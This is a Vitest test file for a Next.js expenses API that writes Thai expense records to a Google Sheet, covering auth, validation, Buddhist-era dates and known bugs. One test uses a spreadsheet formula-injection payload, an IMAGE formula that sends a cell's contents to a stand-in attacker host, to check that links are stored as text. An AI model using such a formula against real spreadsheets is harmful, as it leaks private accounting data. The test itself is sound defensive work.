/**
 * GET/POST /api/expenses against an in-memory spreadsheet.
 */
import { describe, it, expect, vi, beforeEach } from "vitest";

vi.hoisted(() => {
  process.env.GM_SHEET_ID = "sheet-gm";
  process.env.GM_DRIVE_ROOT_FOLDER_ID = "drive-root-gm";
  delete process.env.HR_SHEET_ID;
  delete process.env.HR_DRIVE_ROOT_FOLDER_ID;
});
vi.mock("next-auth", () => ({ getServerSession: vi.fn() }));
vi.mock("googleapis", async () => (await import("./helpers/fakeGoogle")).googleapisMock);

import * as fake from "./helpers/fakeGoogle";
import {
  DEC, NOV, getRequest, jsonRequest, muteConsole, signInGm, signInNoTeam, signInUnconfiguredTeam, signInWithoutToken,
  signOut, validExpense, USER,
} from "./helpers/http";
import { GET, POST } from "@/app/api/expenses/route";
import { formatThaiMonthLabel } from "@/lib/month";

const post = (body: unknown) => POST(jsonRequest("/api/expenses", "POST", body));

beforeEach(() => {
  vi.restoreAllMocks();
  muteConsole();
  fake.resetSpreadsheet();
  signInGm();
});

describe("GET /api/expenses — auth", () => {
  it("returns 401 when not signed in", async () => {
    signOut();
    const res = await GET(getRequest(`/api/expenses?month=${encodeURIComponent(DEC)}`));
    expect(res.status).toBe(401);
    expect(await res.json()).toEqual({ error: "unauthorized" });
  });

  it("returns 401 when the session has no Google access token", async () => {
    signInWithoutToken();
    const res = await GET(getRequest("/api/expenses"));
    expect(res.status).toBe(401);
  });

  it("returns 500 with a Thai message when the session has no team", async () => {
    signInNoTeam();
    const res = await GET(getRequest("/api/expenses"));
    expect(res.status).toBe(500);
    expect((await res.json()).error).toBe("ยังไม่ได้ตั้งค่า Google Sheet ของทีมนี้");
    expect(fake.calls()).toHaveLength(0);
  });

  it("returns 500 when the team has no sheet configured", async () => {
    signInUnconfiguredTeam();
    const res = await GET(getRequest("/api/expenses"));
    expect(res.status).toBe(500);
    expect(fake.calls()).toHaveLength(0);
  });
});

describe("GET /api/expenses — month resolution", () => {
  it("lists the rows of ?month=<tab> parsed from unformatted values", async () => {
    fake.resetSpreadsheet({
      months: {
        [DEC]: [
          { id: "GM00001", documentNumber: "000777", billDate: "2026-12-03", grandTotal: 1250.5, amountBeforeVat: 1168.69, vatAmount: 81.81 },
          { id: "GM00002", status: "ตรวจแล้ว" },
        ],
      },
    });
    const res = await GET(getRequest(`/api/expenses?month=${encodeURIComponent(DEC)}`));
    expect(res.status).toBe(200);
    const body = await res.json();
    expect(body.month).toBe(DEC);
    expect(body.rows.map((r: { id: string }) => r.id)).toEqual(["GM00001", "GM00002"]);
    expect(body.rows[0]).toMatchObject({ documentNumber: "000777", billDate: "2026-12-03", grandTotal: 1250.5 });
    expect(body.rows[1].status).toBe("ตรวจแล้ว");
  });

  it("rejects a junk ?month= with 400 and never creates a tab", async () => {
    const before = fake.tabTitles();
    const res = await GET(getRequest("/api/expenses?month=hello"));
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({ error: "invalid month" });
    expect(fake.tabTitles()).toEqual(before);
    expect(fake.writeCalls()).toHaveLength(0);
  });

  // BUG: isMonthTabName only checks /^\d{4}-\d{2} /, so any "NNNN-NN <anything>"
  // passes and ensureMonthTabExists duplicates the template into a junk tab —
  // exactly what the route's comment says a read must never do.
  it.fails("rejects a month-shaped junk ?month= (\"2569-13 junk\") without creating a tab [BUG-01]", async () => {
    const res = await GET(getRequest(`/api/expenses?month=${encodeURIComponent("2569-13 junk")}`));
    expect(fake.hasTab("2569-13 junk")).toBe(false);
    expect(res.status).toBe(400);
  });

  it("resolves ?billDate= to that bill's month tab", async () => {
    fake.resetSpreadsheet({ months: { [NOV]: [{ id: "GM00009", billDate: "2026-11-20" }] } });
    const res = await GET(getRequest("/api/expenses?billDate=2026-11-15"));
    const body = await res.json();
    expect(res.status).toBe(200);
    expect(body.month).toBe(NOV);
    expect(body.rows).toHaveLength(1);
  });

  // BUG: billDate is not normalised here (POST converts 2569 → 2026), so a
  // Buddhist-era billDate resolves to a bogus "3112-11" tab and creates it.
  it.fails("treats a Buddhist-era ?billDate=2569-11-15 as November 2026, not a new 3112 tab [BUG-01]", async () => {
    const res = await GET(getRequest("/api/expenses?billDate=2569-11-15"));
    expect(fake.hasTab("3112-11 พฤศจิกายน")).toBe(false);
    expect((await res.json()).month).toBe(NOV);
  });

  it("defaults to today's month and creates that tab from the template when missing", async () => {
    const today = formatThaiMonthLabel(new Date());
    expect(fake.hasTab(today)).toBe(false);
    const res = await GET(getRequest("/api/expenses"));
    expect(res.status).toBe(200);
    expect(await res.json()).toEqual({ rows: [], month: today });
    expect(fake.hasTab(today)).toBe(true);
    // The copied tab keeps the template's header row, and the example row (6) is never read as data.
    expect(fake.cell(today, "A5")).toBe("รหัสรายการ");
  });

  it("heals a missing สถานะจ่ายคืน header (Z5) on the template and the month tab", async () => {
    fake.resetSpreadsheet({ repaymentHeader: false, months: { [DEC]: [] } });
    await GET(getRequest(`/api/expenses?month=${encodeURIComponent(DEC)}`));
    expect(fake.cell(fake.TEMPLATE_TAB, "Z5")).toBe("สถานะจ่ายคืน (เฉพาะเงินทดรองจ่าย)");
    expect(fake.cell(DEC, "Z5")).toBe("สถานะจ่ายคืน (เฉพาะเงินทดรองจ่าย)");
  });

  it("returns 500 when the template tab is missing and the month tab must be created", async () => {
    fake.resetSpreadsheet({ template: false });
    const res = await GET(getRequest(`/api/expenses?month=${encodeURIComponent(DEC)}`));
    expect(res.status).toBe(500);
    expect((await res.json()).error).toBe("อ่านข้อมูลจาก Google Sheet ไม่สำเร็จ");
  });

  it("returns 500 with a Thai message when the Sheets read fails", async () => {
    fake.resetSpreadsheet({ months: { [DEC]: [] } });
    fake.failWhen((op) => op === "values.get");
    const res = await GET(getRequest(`/api/expenses?month=${encodeURIComponent(DEC)}`));
    expect(res.status).toBe(500);
    expect((await res.json()).error).toBe("อ่านข้อมูลจาก Google Sheet ไม่สำเร็จ");
  });
});

describe("POST /api/expenses — auth & body", () => {
  it("returns 401 when not signed in", async () => {
    signOut();
    const res = await post(validExpense());
    expect(res.status).toBe(401);
    expect(fake.writeCalls()).toHaveLength(0);
  });

  it("returns 500 when the session has no team", async () => {
    signInNoTeam();
    const res = await post(validExpense());
    expect(res.status).toBe(500);
    expect((await res.json()).error).toBe("ยังไม่ได้ตั้งค่า Google Sheet ของทีมนี้");
  });

  it("returns 400 for a malformed JSON body", async () => {
    const res = await post("{not json");
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({ error: "invalid JSON body" });
    expect(fake.writeCalls()).toHaveLength(0);
  });

  it("returns 400 (missing fields) for a JSON array / string body", async () => {
    expect((await post("[]")).status).toBe(400);
    expect((await post('"text"')).status).toBe(400);
  });

  // `null` parses fine, then parseExpenseInput(null) reads null[field] and
  // throws outside any try/catch — an unhandled exception, not a JSON 400.
  it.fails("returns 400 for a JSON `null` body [BUG-08]", async () => {
    const res = await post("null");
    expect(res.status).toBe(400);
  });
});

describe("POST /api/expenses — validation", () => {
  const labels: [string, string][] = [
    ["fundType", "ประเภทเงิน"],
    ["documentType", "ประเภทเอกสาร"],
    ["documentNumber", "เลขที่เอกสาร"],
    ["billDate", "วันที่ในบิล"],
    ["supplierNameTh", "ชื่อซัพพลายเออร์"],
    ["expenseDetail", "รายละเอียดค่าใช้จ่าย"],
    ["odooCategory", "หมวดหมู่"],
    ["grandTotal", "ยอดรวม"],
  ];
  it.each(labels)("rejects a missing required field %s with 400 naming it", async (field, label) => {
    const body: Record<string, unknown> = validExpense();
    delete body[field];
    const res = await post(body);
    expect(res.status).toBe(400);
    expect((await res.json()).error).toBe(`ข้อมูลไม่ครบ: ${label}`);
    expect(fake.writeCalls()).toHaveLength(0);
  });

  it("treats a whitespace-only required field as missing", async () => {
    const res = await post(validExpense({ supplierNameTh: "   " }));
    expect(res.status).toBe(400);
    expect((await res.json()).error).toBe("ข้อมูลไม่ครบ: ชื่อซัพพลายเออร์");
  });

  it("rejects an unknown fundType", async () => {
    const res = await post(validExpense({ fundType: "เงินสด" }));
    expect(res.status).toBe(400);
    expect((await res.json()).error).toBe("ประเภทเงินไม่ถูกต้อง");
  });

  it("rejects an unknown documentType", async () => {
    const res = await post(validExpense({ documentType: "ใบแจ้งหนี้" }));
    expect(res.status).toBe(400);
    expect((await res.json()).error).toBe("ประเภทเอกสารไม่ถูกต้อง");
  });

  it.each(["2026-02-30", "2568-02-29", "2026-13-01", "01/12/2026", "1999-12-31", "2026-12-1"])(
    "rejects the impossible/malformed bill date %s",
    async (billDate) => {
      const res = await post(validExpense({ billDate }));
      expect(res.status).toBe(400);
      expect((await res.json()).error).toBe("วันที่ในบิลไม่ถูกต้อง");
      expect(fake.writeCalls()).toHaveLength(0);
    }
  );

  it("converts a Buddhist-era bill date (2569-12-01 → 2026-12-01) and files it in ธันวาคม 2569", async () => {
    const res = await post(validExpense({ billDate: "2569-12-01" }));
    expect(res.status).toBe(201);
    expect((await res.json()).row.billDate).toBe("2026-12-01");
    expect(fake.dataRows(DEC)[0].billDate).toBe("2026-12-01");
    expect(fake.hasTab("3112-12 ธันวาคม")).toBe(false);
  });

  it("accepts a Buddhist-era leap day that is real in Gregorian (2567-02-29 → 2024-02-29)", async () => {
    const res = await post(validExpense({ billDate: "2567-02-29" }));
    expect(res.status).toBe(201);
    expect((await res.json()).row.billDate).toBe("2024-02-29");
    expect(fake.hasTab("2567-02 กุมภาพันธ์")).toBe(true);
  });

  it.each([0, -5, "abc", null])("rejects grandTotal=%s", async (grandTotal) => {
    const res = await post(validExpense({ grandTotal }));
    expect(res.status).toBe(400);
    expect((await res.json()).error).toMatch(/จำนวนเงินไม่ถูกต้อง|ข้อมูลไม่ครบ: ยอดรวม/);
  });

  it("rejects a non-numeric amountBeforeVat when hasVat is true", async () => {
    const res = await post(validExpense({ amountBeforeVat: "x" }));
    expect(res.status).toBe(400);
    expect((await res.json()).error).toBe("จำนวนเงินไม่ถูกต้อง");
  });

  it("hasVat=false stores amountBeforeVat = grandTotal and VAT 0, ignoring the sent VAT fields", async () => {
    const res = await post(validExpense({ hasVat: false, amountBeforeVat: 1, vatAmount: 7, grandTotal: 250 }));
    expect(res.status).toBe(201);
    const { row } = await res.json();
    expect(row).toMatchObject({ amountBeforeVat: 250, vatAmount: 0, grandTotal: 250 });
    expect(fake.dataRows(DEC)[0]).toMatchObject({ amountBeforeVat: 250, vatAmount: 0, grandTotal: 250 });
  });

  // GAP: only grandTotal is range-checked; negative before-VAT/VAT amounts are written as-is.
  it.fails("rejects negative amountBeforeVat / vatAmount [BUG-04]", async () => {
    const res = await post(validExpense({ amountBeforeVat: -100, vatAmount: -7, grandTotal: 107 }));
    expect(res.status).toBe(400);
  });
});

describe("POST /api/expenses — happy path", () => {
  it("appends one รอตรวจ row at row 7 of the bill's month tab with system fields filled", async () => {
    fake.resetSpreadsheet({ months: { [DEC]: [] } });
    const res = await post(validExpense());
    expect(res.status).toBe(201);
    const { row } = await res.json();
    expect(row).toMatchObject({
      id: "GM00001",
      status: "รอตรวจ",
      recordedBy: USER.name,
      costCenter: "TD050100", // team default fills an empty cost center
      repaymentStatus: "ยังไม่จ่ายคืน",
      receiptFileLink: "https://drive.google.com/file/d/receipt1/view",
      duplicateWarning: "",
      note: "",
    });
    expect(Number.isNaN(Date.parse(row.recordedAt))).toBe(false);
    expect(fake.cell(DEC, "A7")).toBe("GM00001");
    const [stored] = fake.dataRows(DEC);
    expect(stored).toMatchObject({
      id: "GM00001", status: "รอตรวจ", fundType: "เงินสดย่อย", documentType: "ใบเสร็จรับเงิน",
      billDate: "2026-12-01", supplierNameTh: "ร้านกาแฟทดสอบ", grandTotal: 107, repaymentStatus: "ยังไม่จ่ายคืน",
    });
    // Header/example rows untouched.
    expect(fake.cell(DEC, "A5")).toBe("รหัสรายการ");
    expect(fake.cell(DEC, "A6")).toBe("GM00000");
  });

  it("keeps leading zeros and formula-looking text as literal text", async () => {
    const res = await post(
      validExpense({ documentNumber: "000123", poNumber: "0045", supplierNameTh: "=HYPERLINK(\"x\")", expenseDetail: "+66 ค่าโทร" })
    );
    expect(res.status).toBe(201);
    const append = fake.calls("values.append")[0];
    expect(append.args.valueInputOption).toBe("USER_ENTERED");
    const values = (append.args.requestBody as { values: unknown[][] }).values[0];
    expect(values[6]).toBe("'000123");
    const [stored] = fake.dataRows(DEC);
    expect(stored.documentNumber).toBe("000123");
    expect(stored.poNumber).toBe("0045");
    expect(stored.supplierNameTh).toBe("=HYPERLINK(\"x\")");
    expect(stored.expenseDetail).toBe("+66 ค่าโทร");
    expect(fake.isFormula(DEC, "J7")).toBe(false);
  });

  // rowToValues (lib/sheets.ts) writes receiptFileLink without asTextCell on
  // the assumption that "links are generated by the app", but this route
  // copies it straight from the request body — so "=…" lands as a live
  // formula in the team's accounting sheet.
  it.fails("stores a client-supplied receiptFileLink as text, never as a formula [BUG-07]", async () => {
    const res = await post(validExpense({ receiptFileLink: '=IMAGE("https://attacker.example/x?"&B7)' }));
    expect(res.status).toBe(201);
    expect(fake.isFormula(DEC, "S7")).toBe(false);
  });

  it("two saves at the same moment both land, with distinct ids", async () => {
    fake.resetSpreadsheet({ months: { [DEC]: [{ id: "GM00001" }] } });
    const [a, b] = await Promise.all([post(validExpense({ supplierNameTh: "A" })), post(validExpense({ supplierNameTh: "B" }))]);
    expect([a.status, b.status]).toEqual([201, 201]);
    const ids = [(await a.json()).row.id, (await b.json()).row.id];
    expect(new Set(ids).size).toBe(2);
    expect(fake.dataRows(DEC).map((r) => r.id).sort()).toEqual(["GM00001", ...ids].sort());
  });

  it("two first saves of a new month at the same moment both succeed (tab-creation race)", async () => {
    const [a, b] = await Promise.all([
      post(validExpense({ supplierNameTh: "A", billDate: "2026-10-01" })),
      post(validExpense({ supplierNameTh: "B", billDate: "2026-10-01" })),
    ]);
    expect([a.status, b.status]).toEqual([201, 201]);
    expect(fake.tabTitles().filter((t) => t === "2569-10 ตุลาคม")).toHaveLength(1);
    expect(fake.dataRows("2569-10 ตุลาคม").map((r) => r.supplierNameTh).sort()).toEqual(["A", "B"]);
  });

  it("numbers ids after the highest id in any month tab, sequentially across saves", async () => {
    fake.resetSpreadsheet({ months: { [NOV]: [{ id: "GM00041", billDate: "2026-11-02" }], [DEC]: [{ id: "GM00007" }] } });
    const first = await (await post(validExpense({ supplierNameTh: "A" }))).json();
    const second = await (await post(validExpense({ supplierNameTh: "B" }))).json();
    expect([first.row.id, second.row.id]).toEqual(["GM00042", "GM00043"]);
    expect(fake.dataRows(DEC).map((r) => r.id)).toEqual(["GM00007", "GM00042", "GM00043"]);
  });

  it("files a late entry into the bill's own (earlier) month tab, creating it if needed", async () => {
    fake.resetSpreadsheet({ months: { [DEC]: [] } });
    const res = await post(validExpense({ billDate: "2026-11-28" }));
    expect(res.status).toBe(201);
    expect(fake.dataRows(NOV).map((r) => r.billDate)).toEqual(["2026-11-28"]);
    expect(fake.dataRows(DEC)).toHaveLength(0);
  });

  it("records the client's duplicate warning when the user confirmed a duplicate", async () => {
    const res = await post(validExpense({ duplicateWarning: "อาจซ้ำกับ GM00003" }));
    expect((await res.json()).row.duplicateWarning).toBe("อาจซ้ำกับ GM00003");
    expect(fake.dataRows(DEC)[0].duplicateWarning).toBe("อาจซ้ำกับ GM00003");
  });

  it("returns 500 with a Thai message when the append fails, and writes no row", async () => {
    fake.resetSpreadsheet({ months: { [DEC]: [] } });
    fake.failWhen((op) => op === "values.append");
    const res = await post(validExpense());
    expect(res.status).toBe(500);
    expect((await res.json()).error).toBe("บันทึกรายการลง Google Sheet ไม่สำเร็จ");
    expect(fake.dataRows(DEC)).toHaveLength(0);
  });
});
